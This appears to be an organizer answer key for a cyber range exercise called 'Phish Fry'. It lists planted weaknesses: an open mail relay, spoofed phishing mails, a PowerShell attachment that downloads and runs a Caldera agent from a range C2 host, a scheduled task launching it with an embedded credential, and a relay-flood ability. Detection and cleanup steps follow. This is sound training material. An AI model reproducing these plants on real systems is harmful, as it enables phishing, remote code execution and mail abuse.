# Tier 8: Phish Fry - answer key (organizer-only)

"URGENT: Cayote settlement, sign today" from a spoofed Legal. Consistent with
docs/organizers/answer-keys.md (update its tier-8 rows).

## Plants (exact)

| Plant | Where | Detail |
|---|---|---|
| Open relay | mail postfix | `mynetworks=127.0.0.0/8 10.0.0.0/16` + `default_transport=error`: any blue host can send as anyone, outside delivery bounces, inbound/local unaffected |
| Phish seeds | mail | three mailboxes (`range@`, `billing@`, `ops@`; the last two are fake locals added by apply.sh), Message-IDs `tier8-phish-1..3@range.internal`, spoofed `From: legal@range.internal`, `Reply-To: legal-ext@gmail.com` |
| Attachment | web `/opt/rangeweb/brochures/settlement.ps1` | listed on `/downloads`, served at `/download?file=settlement.ps1`; downloads the STOCK Windows sandcat payload from `10.0.30.20:8888` (`POST /file/download`, headers `file:sandcat.go`, `platform:windows`) to `%PUBLIC%\WindowsUpdate\updater.exe` and runs it with `-server http://10.0.30.20:8888 -group prod,win-ws` |
| ws1 trigger | ws1 task `ACMEE settlement reminder` (every minute, SYSTEM, stamp `.phish-fireat` = build+30 min, marker `.phish-fired`) | wrapper `C:\ProgramData\acmee\phish-run.ps1` downloads the attachment and starts it **as the domain user `aturing`** (credential in the wrapper: fake range password from users.csv) |
| Evidence trail | ws1 | Script Block Logging enabled (`HKLM:\SOFTWARE\Microsoft\Windows\PowerShell\ScriptBlockLogging`) so the run is visible in the logs |

Custom Caldera content: the `Phish Fry` adversary (`tier-8/caldera/`, listed in
`scenario.env` as `CALDERA_ADVERSARIES`) ships the ability `Flood the Range
Mailbox` (impact, T1499.002). It runs on the mail agent: marker-gated on the
mynetworks plant, authorizes `disrupt relay-flood` through the guard
(DESTRUCTIVE=1 + the mail manifest), then sends 200 x 64 KB messages to
`range@` through the open relay - bounded, never unbounded. The ws1 settlement
agent joins with `-group prod,win-ws` and deliberately sits out the rotation
until phase-8 role groups split the roles (spec §3.5/§4).

## Hits (what red does, and the door + recovery for each)

| Hit | Door | Recovery |
|---|---|---|
| ws1 lockout: aturing changes the local Administrator password and blocks 3389 | aturing is a local admin on ws1 (plant) | DSRM-safe local Administrator reset, or Help Desk once the Windows lifeline lands; remove the firewall rule |
| ws2 lockout: via the credential note on ws1 | the note `ws2-credential-note.txt` on ws1 (guest1 login) | same as ws1 |
| relay flood: the range mailbox flooded through the open relay (IMAP times out) | the mynetworks plant (+ `ENABLE_DESTRUCTIVE=1`) | narrow mynetworks back (closes the flood door); delete the flood messages |

## How Blue finds it

- **Easy:** `postconf -n | grep mynetworks` (the widened relay); the phish mail
  in three inboxes with a mismatched Reply-To; `/downloads` listing a `.ps1`.
- **Medium:** `mail.log` relay entries (accepted-from for hosts that never
  authenticate); `Get-ScheduledTask 'ACMEE settlement reminder'` and
  `phish-run.ps1` (the as-aturing launch + embedded credential); Script Block
  log entries for `settlement.ps1`; the `updater.exe` process and its
  connection to 10.0.30.20:8888 on ws1.
- **Hard:** correlate the relay's accepted-from with a compromised agent
  session; the fake `billing@`/`ops@` mailboxes (users nobody recognises);
  the stamp/marker files showing the task was armed at build time.

## Neutralizing without turning anything red

- **Relay:** `sudo postconf -e "mynetworks=127.0.0.0/8"` (keep
  `default_transport=error` if you want outside sending cut too) +
  `systemctl restart postfix`. SMTP AUTH (`permit_sasl_authenticated`) and all
  local delivery stay - the scored mail check keeps passing. Do not disable
  postfix or dovecot.
- **Seeds:** leave as evidence until the incident is written up; then delete
  the three messages and `userdel billing ops`.
- **Attachment:** delete `/opt/rangeweb/brochures/settlement.ps1` (the
  `/downloads` page just lists what is in the directory).
- **ws1:** `Unregister-ScheduledTask 'ACMEE settlement reminder'`, delete
  `C:\ProgramData\acmee\phish-run.ps1`, `.phish-fired`, `.phish-fireat`,
  `C:\Users\Public\settlement.ps1`; kill `updater.exe` and delete it; the
  agent dies with it. Kill switch on ws1: write
  the stop-flag file `scripts/scenario-stop.sh` prints for ws1 over RDP (no SSH channel) or delete
  the task.
- Scored impact: none while planted or neutralized, provided postfix/dovecot
  and the web site stay up.

## Demo notes

- Fire on demand: set `.phish-fireat` on ws1 to two minutes out, delete
  `.phish-fired`, and make sure the web brochure is present.
- Relay demo from a blue host with an agent: `sendmail -f spoofed@range.internal
  victim@range.internal` through 10.0.10.40.
- First event: Medium - stacks with tier-5/9/4.